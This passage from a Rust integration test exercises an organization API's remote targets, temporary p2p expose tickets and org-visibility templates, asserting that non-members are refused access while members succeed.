        assert_eq!(
            env_list["env_bindings"][0]["keyring_key_names"]
                .as_array()
                .unwrap()
                .len(),
            2
        );

        // Phase 3 staging target + p2p expose ticket.
        let target: serde_json::Value = client
            .post(format!("{base}/v1/organizations/{org_id}/remote-targets"))
            .bearer_auth(&owner_tok)
            .json(&serde_json::json!({
                "name": "staging-lab",
                "broker_endpoint": "https://broker.example.test",
                "notes": "Secret-Broker staging"
            }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(target["ok"], true);

        let targets: serde_json::Value = client
            .get(format!("{base}/v1/organizations/{org_id}/remote-targets"))
            .bearer_auth(&member_tok)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(targets["remote_targets"].as_array().unwrap().len(), 1);

        // Member is not yet on the shared project → expose should fail.
        let expose_forbidden = client
            .post(format!("{base}/v1/organizations/{org_id}/p2p-expose"))
            .bearer_auth(&member_tok)
            .json(&serde_json::json!({
                "shared_project_id": sp_id,
                "service_name": "web",
                "expires_in_hours": 2
            }))
            .send()
            .await
            .unwrap();
        assert_eq!(expose_forbidden.status(), StatusCode::FORBIDDEN);

        // Owner (project member) can mint a temporary expose ticket.
        let expose_resp = client
            .post(format!("{base}/v1/organizations/{org_id}/p2p-expose"))
            .bearer_auth(&owner_tok)
            .json(&serde_json::json!({
                "shared_project_id": sp_id,
                "service_name": "web",
                "expires_in_hours": 2
            }))
            .send()
            .await
            .unwrap();
        assert_eq!(expose_resp.status(), StatusCode::CREATED);
        let expose: serde_json::Value = expose_resp.json().await.unwrap();
        assert_eq!(expose["ok"], true);
        assert_eq!(expose["shared_project_id"], sp_id);
        assert_eq!(expose["service_name"], "web");
        let ticket_id = expose["expose_ticket_id"].as_str().unwrap().to_string();
        assert!(ticket_id.starts_with("opex_"));

        let revoke: serde_json::Value = client
            .delete(format!(
                "{base}/v1/organizations/{org_id}/p2p-expose/{ticket_id}"
            ))
            .bearer_auth(&owner_tok)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(revoke["revoked"], true);

        // visibility=org template: member can see/acquire; paid non-member cannot.
        let pkg_bytes = make_spec_tplpkg("web", vec![]);
        let tpl_pub: serde_json::Value = client
            .post(format!("{base}/v1/templates"))
            .bearer_auth(&owner_tok)
            .json(&serde_json::json!({
                "slug": "org-web-starter",
                "name": "Org Web Starter",
                "profile": "web",
                "visibility": "org",
                "org_id": org_id,
                "version": "1.0.0",
                "tplpkg_b64": B64.encode(&pkg_bytes)
            }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert!(
            tpl_pub["template_id"].as_str().is_some(),
            "org template publish failed: {tpl_pub}"
        );
        let tpl_id = tpl_pub["template_id"].as_str().unwrap().to_string();

        let member_list: serde_json::Value = client
            .get(format!("{base}/v1/templates?visibility=org"))
            .bearer_auth(&member_tok)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert!(
            member_list["templates"]
                .as_array()
                .unwrap()
                .iter()
                .any(|t| t["id"] == tpl_id),
            "org member should see visibility=org template"
        );

        let outsider_list: serde_json::Value = client
            .get(format!("{base}/v1/templates?visibility=org"))
            .bearer_auth(&outsider_tok)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert!(
            outsider_list["templates"]
                .as_array()
                .unwrap()
                .iter()
                .all(|t| t["id"] != tpl_id),
            "paid non-member must not list org template"
        );

        let outsider_acq = client
            .post(format!("{base}/v1/templates/{tpl_id}/acquire"))
            .bearer_auth(&outsider_tok)
            .send()
            .await
            .unwrap();
        assert_eq!(
            outsider_acq.status(),
            StatusCode::FORBIDDEN,
            "paid non-member must not acquire org template"
        );

        let member_acq = client
            .post(format!("{base}/v1/templates/{tpl_id}/acquire"))
            .bearer_auth(&member_tok)
            .send()
            .await
            .unwrap();
        assert!(
            member_acq.status().is_success(),
            "org member acquire failed: {}",
            member_acq.status()
        );

        handle.abort();
    }
}
